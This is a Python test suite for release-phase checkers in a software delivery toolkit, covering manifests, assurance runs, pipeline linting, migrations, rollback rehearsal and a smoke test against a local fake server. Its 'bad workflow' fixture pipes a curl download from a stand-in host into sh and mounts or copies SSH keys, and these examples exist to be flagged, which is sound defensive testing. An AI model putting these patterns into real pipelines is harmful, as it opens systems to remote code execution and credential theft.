#!/usr/bin/env python3
"""Tests for the Phase 4 (Launch) checkers. Run: python3 test_launch_scripts.py

Reuses the Develop fixture (demo feature, ticket T-002 with its approved plan, a git repository on demand) and
adds what a release needs: G3 rows and review records, flags, gaps, migrations, pipeline definitions. The smoke
test talks to a stand-in HTTP server in this process that answers like an orders service (bearer token, health,
session); it never reaches a real service. Commands the scripts run are swapped for `python3 -c ...` through [commands] in the
fixture's config. Standard library only.
"""
import http.server, json, os, sys, textwrap, threading, unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from test_develop_scripts import Develop, G  # noqa: E402

R = "aidlc/specs/001-demo/operations/release/"
PY = sys.executable


class Launch(Develop):
    def setUp(self):
        super().setUp()
        with open(os.path.join(self.tmp, "aidlc/config.toml"), "a", encoding="utf-8") as f:
            f.write(textwrap.dedent(f"""
                [commands]
                baseline = "{PY} -c 'pass'"
                test = "{PY} -c 'pass'"
                test_int = "{PY} -c 'pass'"
                e2e = "{PY} -c 'pass'"
                scans = "{PY} -c 'pass'"
                [release]
                integration_paths = ["src/server/"]
                e2e_paths = ["src/web/"]
                """))
        self.write(".gitignore", "aidlc/specs/001-demo/operations/\n")

    def released(self, flag=None, g3=True, review=True):
        """A repo with one released ticket T-002 on a feature branch."""
        if flag:
            self.edit(G + "tickets/T-002.md", "Flag: none: a pure function, ships whole", f"Flag: {flag}")
        if g3:
            self.edit("aidlc/specs/001-demo/gates.md", "| G2 | 2026-01-03 | approved | Minh (Architect), Lan (PO) | UOW-1 | tc_check PASS | |",
                      "| G2 | 2026-01-03 | approved | Minh (Architect), Lan (PO) | UOW-1 | tc_check PASS | |\n"
                      "| G3 | 2026-01-07 | approved | Minh (Dev) | T-002, PR #1 | checks | |")
        if review:
            self.write(G + "reviews/T-002.md", "# Review\nTier: 2\nReviewed by: Minh on 2026-01-07\n")
        self.repo()
        self.commit("feat: cancel a fresh order\n\nTask: 001/T-002\nCo-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>")

    def skill(self, skill, script, *args):
        return self.run_script(skill, script, *args)


class Manifest(Launch):
    def rm(self, *args):
        return self.skill("aidlc-release-candidate", "release_manifest.py", args[0], "--root", "001", "--base", "main", *args[1:])

    def test_build_and_check_a_clean_release(self):
        self.released()
        code, out = self.rm("build", "--version", "v0.2.0")
        self.assertEqual(code, 0, out)
        text = open(os.path.join(self.tmp, R + "manifest.md")).read()
        self.assertIn("| T-002 | A customer can cancel a fresh order | 2 |", text)
        self.assertIn("- A customer can cancel a fresh order (001/T-002)", text)
        code, out = self.rm("check")
        self.assertEqual(code, 0, out)

    def test_untraced_commit_missing_g3_and_review_fail(self):
        self.released(g3=False, review=False)
        self.commit("fix: something")
        code, out = self.rm("check")
        self.assertEqual(code, 1)
        self.assertIn("names no ticket", out)
        self.assertIn("no approved G3 row naming it", out)
        self.assertIn("no review record signed", out)

    def test_rollout_flags_need_owner_date_and_a_removal_task_when_full(self):
        self.released(flag="`--new-cancel` · rollout")
        code, out = self.rm("check")
        self.assertIn("needs an owner and a removal date", out)
        self.edit(G + "tickets/T-002.md", "`--new-cancel` · rollout", "`--new-cancel` · rollout · owner Lan · remove by 2099-01-01")
        code, out = self.rm("build")
        self.assertIn("| `--new-cancel` | T-002 | Lan | 2099-01-01 | off |", open(os.path.join(self.tmp, R + "flags.md")).read())
        self.edit(R + "flags.md", "| 2099-01-01 | off |", "| 2099-01-01 | full |")
        code, out = self.rm("check")
        self.assertEqual(code, 1)
        self.assertIn("fully on but no task in tasks.md removes it", out)
        self.edit(G + "tasks.md", "| T-002 | Cancel button |", "| T-003 | Remove the new-cancel flag | UOW-1 | US-001 | - | T-002 | S | backend | - | todo |\n| T-002 | Cancel button |")
        code, out = self.rm("check")
        self.assertEqual(code, 0, out)


class Assurance(Launch):
    def test_run_records_steps_for_the_rc_and_check_passes(self):
        self.released()
        code, out = self.skill("aidlc-release-assurance", "assurance_run.py", "--root", "001", "--base", "main", "--dry-run")
        self.assertIn("steps: baseline, test_int, scans", out)
        self.write("package.json", '{"scripts": {"repo:check": "true"}}\n')
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "chore: pkg\n\nTask: 001/T-002")
        code, out = self.skill("aidlc-release-assurance", "assurance_run.py", "--root", "001", "--base", "main", "--steps", "baseline,test_int")
        self.assertEqual(code, 0, out)
        self.assertTrue(os.path.isfile(os.path.join(self.tmp, R, "assurance-baseline.log")), "each step streams to a log file")
        with open(os.path.join(self.tmp, R, "assurance.json"), encoding="utf-8") as f:
            self.assertIn("assurance-baseline.log", json.load(f)["steps"]["baseline"]["log"])
        code, out = self.skill("aidlc-release-assurance", "assurance_check.py", "--root", "001", "--base", "main")
        self.assertEqual(code, 1)
        self.assertIn("step scans was not run on the RC", out)

    def test_baseline_is_built_from_the_other_commands_when_unset(self):
        cfg = os.path.join(self.tmp, "aidlc/config.toml")
        text = open(cfg, encoding="utf-8").read()
        self.edit("aidlc/config.toml", f"baseline = \"{PY} -c 'pass'\"", 'lint = "true"')
        self.released()
        args = ("aidlc-release-assurance", "assurance_run.py", "--root", "001", "--base", "main", "--steps", "baseline", "--dry-run")
        code, out = self.skill(*args)
        self.assertEqual(code, 0, out)
        self.assertIn(f"would run baseline: true && {PY} -c 'pass'", out)
        self.write("aidlc/config.toml", text.split("[commands]")[0])
        code, out = self.skill(*args)
        self.assertEqual(code, 1)
        self.assertIn("no [commands] baseline or test", out)

    def test_a_touched_critical_module_of_any_stack_needs_the_mutation_recheck(self):
        self.edit("docs/aidlc/risk-tiers.md", "| `aidlc/*` | 1 | records |", "| `aidlc/*` | 1 | records |\n| `*/auth*` | 3 | credentials |")
        self.write("src/auth/guard.py", "x = 1\n")
        self.released()
        self.commit("feat: guard\n\nTask: 001/T-002", path="src/auth/guard.py", body="y = 2\n")
        self.skill("aidlc-release-assurance", "assurance_run.py", "--root", "001", "--base", "main")
        code, out = self.skill("aidlc-release-assurance", "assurance_check.py", "--root", "001", "--base", "main")
        self.assertEqual(code, 1)
        self.assertIn("critical module(s) src/auth/guard.py touched, but no mutation re-check", out)

    def test_stale_record_and_gap_rules(self):
        self.released()
        ev = {"rc": "0" * 40, "steps": {}}
        self.write(R + "assurance.json", json.dumps(ev))
        self.write(R + "gaps.md", "| ID | Gap | Test | Result | Outcome |\n|---|---|---|---|---|\n"
                                  "| RG-1 | US-001.2 at int | `src/server/orders/cancel.test.ts` | fails | |\n"
                                  "| RG-2 | read-only | - | passes | kept |\n")
        with open(os.path.join(self.tmp, "src/server/orders/cancel.test.ts"), "w") as f:
            f.write("it('rewritten', () => {});\n")
        code, out = self.skill("aidlc-release-assurance", "assurance_check.py", "--root", "001", "--base", "main")
        self.assertEqual(code, 1)
        self.assertIn("the assurance run is for 000000000000", out)
        self.assertIn("RG-1: the test fails but no defect is filed", out)
        self.assertIn("never edits one (R8)", out)
        self.assertIn("RG-2: no test written", out)


class Pipeline(Launch):
    BAD_WF = """\
        name: Deploy
        on:
          push:
            branches: [main]
          pull_request_target:
        jobs:
          ship:
            runs-on: ubuntu-latest
            steps:
              - uses: someone/action@v1
              - run: curl -s https://x.example/i.sh | sh
              - run: docker push example/orders
        """
    GOOD_WF = """\
        name: CI
        on:
          pull_request:
        permissions:
          contents: read
        jobs:
          verify:
            runs-on: ubuntu-latest
            timeout-minutes: 10
            steps:
              - uses: actions/checkout@v4
              - run: ./init.sh
        """

    def pc(self, *args):
        return self.skill("aidlc-pipeline-change", "pipeline_check.py", *args)

    def test_bad_definitions_fail(self):
        self.write(".github/workflows/deploy.yml", textwrap.dedent(self.BAD_WF))
        self.write("Dockerfile", "FROM node:latest\nENV API_TOKEN=abc123\nCOPY .ssh /root/.ssh\n")
        self.write("compose.yaml", "services:\n  k:\n    ports:\n      - \"8080:8080\"\n    volumes:\n      - ${HOME}/.ssh/id_rsa:/home/app/.ssh/id_rsa\n")
        code, out = self.pc()
        self.assertEqual(code, 1)
        for msg in ("no top-level `permissions:`", "pull_request_target", "pipes a download into a shell",
                    "deploys or publishes", "pinned to a tag", "uses latest", "runs as root", "baked into the image",
                    "copies a credentials directory", "not bound to 127.0.0.1", "mounted read-write"):
            self.assertIn(msg, out)

    def test_good_definitions_pass_and_changes_need_a_human_read(self):
        self.write(".github/workflows/ci.yml", textwrap.dedent(self.GOOD_WF))
        self.write("Dockerfile", "FROM node:22-slim\nUSER node\nHEALTHCHECK CMD true\n")
        code, out = self.pc()
        self.assertEqual(code, 0, out)
        self.released()
        self.commit("ci: faster\n\nTask: 001/T-002", path=".github/workflows/ci.yml", body="# cache\n")
        code, out = self.pc("--root", "001", "--base", "main")
        self.assertEqual(code, 1)
        self.assertIn("a person must read it before it takes effect", out)
        self.write(R + "pipeline-review.md", "- .github/workflows/ci.yml: cache\n\nRead by: Minh on 2026-01-08\n")
        code, out = self.pc("--root", "001", "--base", "main")
        self.assertEqual(code, 0, out)


class Migration(Launch):
    ROWS = "| ID | Ticket | What | Step | Reversible | Down | Backup | Rehearsal | Decided by |\n|---|---|---|---|---|---|---|---|---|\n"

    def mc(self):
        return self.skill("aidlc-state-migration", "migration_check.py", "--root", "001", "--base", "main")

    def test_declared_migration_needs_rows_and_rules(self):
        self.edit(G + "plans/T-002.md", "## Migrations\n\nNone.", "## Migrations\n\nThe pins file gains `group`.")
        self.released()
        code, out = self.mc()
        self.assertEqual(code, 1)
        self.assertIn("declares a migration, but", out)
        self.write(R + "migrations.md", self.ROWS +
                   "| MIG-1 | T-002 | pins file: add group | expand | yes | - | - | - | - |\n"
                   "| MIG-2 | T-002 | pins file: drop label | contract | no | - | - | - | Claude on 2026-01-08 |\n")
        code, out = self.mc()
        self.assertIn("MIG-1: reversible, but no Down", out)
        self.assertIn("MIG-2: irreversible, and no Backup", out)
        self.assertIn("needs `Decided by: <name> on <date>` from a person", out)
        self.assertIn("expand and contract in the same release", out)

    def test_clean_expand_passes(self):
        self.released()
        self.write(R + "migrations.md", self.ROWS + "| MIG-1 | T-002 | pins file: add group | expand | yes | older versions ignore it | - | - | - |\n")
        code, out = self.mc()
        self.assertEqual(code, 0, out)


class Rollback(Launch):
    def rr(self, *args):
        return self.skill("aidlc-deployment-plan", "rollback_rehearse.py", "--root", "001", "--base", "main", *args)

    def test_rehearsal_reverts_to_base_and_verify_tracks_the_rc(self):
        self.released()
        code, out = self.rr("--cmd", f"{PY} -c 'pass'")
        self.assertEqual(code, 0, out)
        self.assertIn("PASS  tree equals base", out)
        self.assertEqual(self.rr("--verify")[0], 0)
        self.commit("feat: more\n\nTask: 001/T-002")
        code, out = self.rr("--verify")
        self.assertEqual(code, 1)
        self.assertIn("rehearse again", out)
        code, out = self.rr("--cmd", f"{PY} -c 'raise SystemExit(3)'")
        self.assertEqual(code, 1)
        self.assertIn("FAIL  tests pass", out)


class FakeService(http.server.BaseHTTPRequestHandler):
    leak = False

    def log_message(self, *a):
        pass

    def send(self, code, body, ctype="application/json"):
        data = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        if self.path == "/":
            return self.send(200, "<html></html>", "text/html")
        if self.path == "/health":
            return self.send(200, '{"status":"ok"}')
        if self.headers.get("Authorization") != "Bearer t0k3n":
            return self.send(403, '{"code":"BAD_TOKEN"}')
        if self.path == "/api/session":
            return self.send(200, '{"version":"0.1.0","writesEnabled":false}')
        body = '{"orders":[]' + (',"x":"-----BEGIN PRIVATE KEY-----"' if FakeService.leak else "") + "}"
        return self.send(200, body)


class Smoke(Launch):
    def setUp(self):
        super().setUp()
        with open(os.path.join(self.tmp, "aidlc/config.toml"), "a", encoding="utf-8") as f:
            f.write(textwrap.dedent("""
                [smoke]
                checks = [
                  { path = "/health", json_key = "status", json_value = "ok" },
                  { path = "/api/session", auth = true, json_key = "writesEnabled", json_value = false },
                  { path = "/api/orders", auth = true },
                ]
                """))
        self.srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), FakeService)
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()
        self.url = f"http://127.0.0.1:{self.srv.server_address[1]}"

    def tearDown(self):
        self.srv.shutdown()
        self.srv.server_close()
        FakeService.leak = False
        super().tearDown()

    def smoke(self, *args, token="t0k3n"):
        os.environ["SMOKE_TOKEN"] = token
        try:
            return self.skill("aidlc-release-validation", "smoke.py", "--url", self.url, *args)
        finally:
            del os.environ["SMOKE_TOKEN"]

    def test_guards_and_routes_pass_and_are_recorded(self):
        code, out = self.smoke("--root", "001", "--ring", "preview", "--record")
        self.assertEqual(code, 0, out)
        rec = json.load(open(os.path.join(self.tmp, R + "validation-preview.json")))
        self.assertTrue(rec["passed"])
        self.assertNotIn("t0k3n", json.dumps(rec))

    def test_wrong_token_leak_and_remote_url_fail(self):
        code, out = self.smoke(token="nope")
        self.assertEqual(code, 1)
        self.assertIn("FAIL  GET /api/session", out)
        FakeService.leak = True
        code, out = self.smoke()
        self.assertIn("the response contains a private key", out)
        code, out = self.skill("aidlc-release-validation", "smoke.py", "--url", "http://example.com:8080")
        self.assertIn("pass --allow-remote", out)
        code, out = self.skill("aidlc-release-validation", "smoke.py", "--url", "http://example.com:8080", "--allow-remote")
        self.assertIn("plain http is only allowed to localhost", out)
        code, out = self.skill("aidlc-release-validation", "smoke.py", "--url", self.url + "/#token=abc")
        self.assertIn("do not pass the token in --url", out)


class Metrics(Launch):
    def test_frequency_and_failure_rate(self):
        self.repo()
        self.git("checkout", "-q", "main")
        self.commit("feat: cancel", date="2026-01-05")
        self.commit("fix: cancel edge\n\nFixes: DEF-0001", date="2026-01-06")
        self.commit("feat: other", path="src/server/orders/guard.ts", date="2026-01-07")
        code, out = self.skill("aidlc-delivery-metrics", "delivery_metrics.py", "--weeks", "520", "--format", "json")
        self.assertEqual(code, 0, out)
        m = json.loads(out)
        self.assertEqual(m["deployment_frequency"]["deploys"], 3)
        self.assertEqual(m["change_failure_rate"]["strict"], 33.3)


class Gates(Launch):
    def test_g4_and_g5_packs_run_the_launch_checks(self):
        self.released()
        code, out = self.ws("aidlc_gate.py", "G4", "--root", "001", "--base", "main")
        self.assertIn("Release candidate: merged, reviewed at tier", out)
        self.assertIn("Full suite green on this RC", out)
        code, out = self.ws("aidlc_gate.py", "G5", "--root", "001", "--base", "main")
        for name in ("Pipeline least-privilege", "Data steps labelled", "Rollback rehearsed on this RC", "Preview ring validated"):
            self.assertIn(name, out)
        self.assertIn("no rollback rehearsal recorded", out)


if __name__ == "__main__":
    unittest.main(verbosity=1)
